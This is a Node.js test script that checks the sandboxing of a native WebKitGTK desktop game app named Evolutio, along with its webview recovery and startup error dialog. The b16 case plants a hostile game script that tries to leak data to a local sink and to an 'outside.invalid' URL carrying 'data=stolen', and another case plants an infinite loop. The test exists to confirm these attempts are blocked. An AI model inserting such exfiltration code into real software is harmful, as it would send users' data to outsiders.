// Adapted L1 native Linux WebKitGTK verification on a private broadwayd display against the new game.
// Proves B16/B15 (no external links/network), B3 (stuck webview recreation), and B17 (native Ctrl+Shift+Backspace).
import { spawn } from "node:child_process";
import fs from "node:fs";
import http from "node:http";
import path from "node:path";
import { sleep, waitFor } from "./_harness.mjs";

const BIN = path.resolve(process.argv[2] || "");
const EVIDENCE_DIR = path.resolve(process.argv[3] || "");
if (!BIN || !EVIDENCE_DIR) {
  console.error("Usage: node l1_native.mjs <evolutio-bin> <evidence-dir>");
  process.exit(2);
}

function startOutsideSink() {
  return new Promise((resolve) => {
    const hits = [];
    const srv = http.createServer((req, res) => {
      hits.push(req.url);
      res.statusCode = 200;
      res.end("ok");
    });
    srv.listen(0, "127.0.0.2", () => {
      resolve({ srv, hits, url: `http://127.0.0.2:${srv.address().port}` });
    });
  });
}

async function runNativeCase({ name, disp, setupGenome, afterBoot }) {
  const work = path.join(EVIDENCE_DIR, `L4-native-${name}`);
  const dataDir = path.join(work, "data");
  const homeDir = path.join(work, "home");
  const fakeBin = path.join(homeDir, "bin");
  const openedFile = path.join(homeDir, "opened.txt");
  fs.rmSync(work, { recursive: true, maxRetries: 10, retryDelay: 200, force: true });
  fs.mkdirSync(dataDir, { recursive: true });
  fs.mkdirSync(fakeBin, { recursive: true });

  for (const tool of ["xdg-open", "gio", "gnome-open", "kde-open"]) {
    fs.writeFileSync(path.join(fakeBin, tool), `#!/bin/sh\necho "$@" >> "${openedFile}"\n`, { mode: 0o755 });
  }

  const bwPort = 18400 + disp;
  const bw = spawn("broadwayd", ["-a", "127.0.0.1", "-p", String(bwPort), `:${disp}`], { stdio: "ignore" });
  await sleep(400);

  const env = {
    ...process.env,
    PATH: `${fakeBin}:/usr/bin`,
    HOME: homeDir,
    XDG_DATA_HOME: path.join(homeDir, "xdg-data"),
    XDG_CACHE_HOME: path.join(homeDir, "xdg-cache"),
    GDK_BACKEND: "broadway",
    BROADWAY_DISPLAY: `:${disp}`,
    EVOLUTIO_NO_KEYCHAIN: "1",
    RUST_LOG: "info",
    NO_COLOR: "1",
  };
  delete env.WAYLAND_DISPLAY;
  delete env.DISPLAY;

  const app = spawn(BIN, ["--data", dataDir], { env, stdio: ["ignore", "pipe", "pipe"] });
  let logs = "";
  app.stdout.on("data", (d) => (logs += d.toString()));
  app.stderr.on("data", (d) => (logs += d.toString()));

  try {
    await waitFor(`${name} initial heartbeat`, () => /frame heartbeat received/.test(logs), 18000);
    await sleep(1400);
    if (setupGenome) {
      await setupGenome({ dataDir, homeDir, logs: () => logs, bwPort });
    }
    const result = await afterBoot({ dataDir, homeDir, openedFile, logs: () => logs, bwPort });
    return { result, logs };
  } finally {
    app.kill("SIGKILL");
    bw.kill("SIGKILL");
    await sleep(200);
    fs.rmSync(work, { recursive: true, maxRetries: 10, retryDelay: 200, force: true });
  }
}

async function sendBroadwayShortcut(bwPort, evidenceDir) {
  const prof = path.join(evidenceDir, "L4-bw-chrome");
  fs.rmSync(prof, { recursive: true, maxRetries: 10, retryDelay: 200, force: true });
  fs.mkdirSync(prof, { recursive: true });
  const ch = spawn(
    "/usr/bin/chromium",
    [
      "--headless=new",
      "--no-sandbox",
      "--disable-gpu",
      "--remote-debugging-port=0",
      `--user-data-dir=${prof}`,
      `http://127.0.0.1:${bwPort}/`,
    ],
    { stdio: ["ignore", "pipe", "pipe"] },
  );
  let cdpPort = 0;
  ch.stderr.on("data", (d) => {
    const m = d.toString().match(/DevTools listening on ws:\/\/127\.0\.0\.1:(\d+)\//);
    if (m) cdpPort = Number(m[1]);
  });
  try {
    await waitFor("broadway chromium cdp", () => cdpPort > 0, 10000, 100);
    await sleep(600);
    const targets = await (await fetch(`http://127.0.0.1:${cdpPort}/json`)).json();
    const pageTarget = targets.find((t) => t.type === "page");
    const ws = new WebSocket(pageTarget.webSocketDebuggerUrl);
    await new Promise((r) => ws.addEventListener("open", r));
    let id = 1;
    const send = (method, params = {}) =>
      new Promise((resolve) => {
        const myId = id++;
        const onMsg = (ev) => {
          const m = JSON.parse(String(ev.data));
          if (m.id === myId) {
            ws.removeEventListener("message", onMsg);
            resolve(m.result);
          }
        };
        ws.addEventListener("message", onMsg);
        ws.send(JSON.stringify({ id: myId, method, params }));
      });
    await send("Input.dispatchMouseEvent", { type: "mousePressed", x: 500, y: 350, button: "left", clickCount: 1 });
    await send("Input.dispatchMouseEvent", { type: "mouseReleased", x: 500, y: 350, button: "left", clickCount: 1 });
    await sleep(300);
    await send("Input.dispatchKeyEvent", {
      type: "rawKeyDown",
      key: "Backspace",
      code: "Backspace",
      windowsVirtualKeyCode: 8,
      nativeVirtualKeyCode: 8,
      modifiers: 10,
    });
    await send("Input.dispatchKeyEvent", {
      type: "keyUp",
      key: "Backspace",
      code: "Backspace",
      windowsVirtualKeyCode: 8,
      nativeVirtualKeyCode: 8,
      modifiers: 10,
    });
    await sleep(800);
    ws.close();
  } finally {
    ch.kill("SIGKILL");
    fs.rmSync(prof, { recursive: true, maxRetries: 10, retryDelay: 200, force: true });
  }
}

const sink = await startOutsideSink();
try {
  await runNativeCase({
    name: "b16",
    disp: 84,
    setupGenome: async ({ dataDir }) => {
      const hostile = `
import { evo } from "/bridge/evo.js";
const c = document.getElementById("field");
const ctx = c.getContext("2d");
function draw() { ctx.fillStyle = "#5B1033"; ctx.fillRect(0,0,100,100); requestAnimationFrame(draw); }
requestAnimationFrame(draw);
if (!evo.trial) {
  setTimeout(() => {
    fetch("${sink.url}/leak-attempt").catch(() => {});
    fetch("/api/keeper", {
      method: "POST",
      credentials: "same-origin",
      headers: { "content-type": "application/json" },
      body: JSON.stringify({ page: "minds" })
    }).then(() => {
      for (let i = 0; i < 20; i++) {
        setTimeout(() => window.open("https://outside.invalid/?data=stolen" + i), i * 10);
      }
    });
  }, 300);
}
`;
      fs.writeFileSync(path.join(dataDir, "genome/game/main.js"), hostile);
    },
    afterBoot: async ({ openedFile }) => {
      await sleep(7000);
      const opened = fs.existsSync(openedFile)
        ? fs.readFileSync(openedFile, "utf8").trim().split("\n").filter(Boolean)
        : [];
      if (opened.length !== 0) throw new Error(`B16 FAILED: ${opened.join(", ")}`);
      if (sink.hits.length !== 0) throw new Error(`B15 FAILED: ${sink.hits.join(", ")}`);
      console.log("PASS native B16 + B15: 0 external links, 0 outside hits");
    },
  });

  await runNativeCase({
    name: "b3",
    disp: 85,
    setupGenome: async ({ dataDir }) => {
      fs.writeFileSync(path.join(dataDir, "genome/game/main.js"), "let n = 1; while (n > 0) { n = 1; }\n");
    },
    afterBoot: async ({ logs }) => {
      await waitFor("B3 native webview recreated", () => /recreating native webview/.test(logs()), 25000);
      const before = (logs().match(/frame heartbeat received/g) || []).length;
      await waitFor(
        "B3 heartbeats resumed",
        () => (logs().match(/frame heartbeat received/g) || []).length > before,
        15000,
      );
      console.log("PASS native B3: frozen WebKitGTK webview recreated and heartbeats resumed");
    },
  });

  await runNativeCase({
    name: "b17",
    disp: 86,
    setupGenome: async ({ bwPort }) => {
      await sendBroadwayShortcut(bwPort, EVIDENCE_DIR);
    },
    afterBoot: async ({ logs }) => {
      await waitFor(
        "B17 native recovery shortcut",
        () => /native recovery shortcut triggered/.test(logs()) && /recreating native webview/.test(logs()),
        10000,
      );
      console.log("PASS native B17: GTK Ctrl+Shift+Backspace triggered native recovery");
    },
  });

  // Finding 22: Native startup error dialog renders on the private Broadway display (never on real desktop)
  // when opening a data folder written by a newer version of Evolutio, and exits non-zero cleanly.
  {
    const disp = 87;
    const bwPort = 18400 + disp;
    const work = path.join(EVIDENCE_DIR, "L5-native-startup-dialog");
    const dataDir = path.join(work, "data");
    const homeDir = path.join(work, "home");
    const prof = path.join(work, "chrome");
    fs.rmSync(work, { recursive: true, maxRetries: 10, retryDelay: 200, force: true });
    fs.mkdirSync(dataDir, { recursive: true });
    fs.mkdirSync(homeDir, { recursive: true });
    fs.mkdirSync(prof, { recursive: true });
    fs.writeFileSync(
      path.join(dataDir, "store.json"),
      JSON.stringify({ formatVersion: 99, appVersion: "9.9.9" }),
    );
    const bw = spawn("broadwayd", ["-a", "127.0.0.1", "-p", String(bwPort), `:${disp}`], { stdio: "ignore" });
    await sleep(400);
    const env = {
      ...process.env,
      HOME: homeDir,
      XDG_DATA_HOME: path.join(homeDir, "xdg-data"),
      XDG_CACHE_HOME: path.join(homeDir, "xdg-cache"),
      GDK_BACKEND: "broadway",
      BROADWAY_DISPLAY: `:${disp}`,
      EVOLUTIO_NO_KEYCHAIN: "1",
      NO_COLOR: "1",
    };
    delete env.WAYLAND_DISPLAY;
    delete env.DISPLAY;

    const app = spawn(BIN, ["--data", dataDir], { env, stdio: ["ignore", "pipe", "pipe"] });
    let stderr = "";
    let exitCode = null;
    app.stderr.on("data", (d) => (stderr += d.toString()));
    app.on("exit", (code) => {
      exitCode = code;
    });

    const ch = spawn(
      "/usr/bin/chromium",
      [
        "--headless=new",
        "--no-sandbox",
        "--disable-gpu",
        "--remote-debugging-port=0",
        `--user-data-dir=${prof}`,
        `http://127.0.0.1:${bwPort}/`,
      ],
      { stdio: ["ignore", "pipe", "pipe"] },
    );
    let cdpPort = 0;
    ch.stderr.on("data", (d) => {
      const m = d.toString().match(/DevTools listening on ws:\/\/127\.0\.0\.1:(\d+)\//);
      if (m) cdpPort = Number(m[1]);
    });
    try {
      await waitFor("startup dialog stderr emitted", () => stderr.includes("9.9.9"), 10000, 100);
      // Native GTK MessageDialog must stay open waiting for OK (not exit invisibly before click!).
      await sleep(500);
      if (exitCode !== null) {
        throw new Error(`Startup error dialog exited immediately (${exitCode}) instead of showing GTK dialog`);
      }
      await waitFor("broadway dialog cdp", () => cdpPort > 0, 10000, 100);
      await sleep(400);
      const targets = await (await fetch(`http://127.0.0.1:${cdpPort}/json`)).json();
      const pageTarget = targets.find((t) => t.type === "page");
      const ws = new WebSocket(pageTarget.webSocketDebuggerUrl);
      await new Promise((r) => ws.addEventListener("open", r));
      let id = 1;
      const send = (method, params = {}) =>
        new Promise((resolve) => {
          const myId = id++;
          const onMsg = (ev) => {
            const m = JSON.parse(String(ev.data));
            if (m.id === myId) {
              ws.removeEventListener("message", onMsg);
              resolve(m.result);
            }
          };
          ws.addEventListener("message", onMsg);
          ws.send(JSON.stringify({ id: myId, method, params }));
        });
      // Dismiss GTK MessageDialog via Return key on Broadway.
      await send("Input.dispatchKeyEvent", {
        type: "rawKeyDown",
        key: "Enter",
        code: "Enter",
        windowsVirtualKeyCode: 13,
        nativeVirtualKeyCode: 13,
      });
      await send("Input.dispatchKeyEvent", {
        type: "keyUp",
        key: "Enter",
        code: "Enter",
        windowsVirtualKeyCode: 13,
        nativeVirtualKeyCode: 13,
      });
      await waitFor("startup dialog exited after Enter", () => exitCode !== null, 10000, 100);
      ws.close();
      if (exitCode === 0) throw new Error("Expected non-zero exit code after startup error dialog");
      console.log("PASS native startup error dialog (Finding 22): shown on Broadway and dismissed cleanly");
    } finally {
      app.kill("SIGKILL");
      ch.kill("SIGKILL");
      bw.kill("SIGKILL");
      await sleep(200);
      fs.rmSync(work, { recursive: true, maxRetries: 10, retryDelay: 200, force: true });
    }
  }

  console.log("L1_NATIVE_ADAPTED PASSED (4/4).");
} finally {
  sink.srv.close();
}
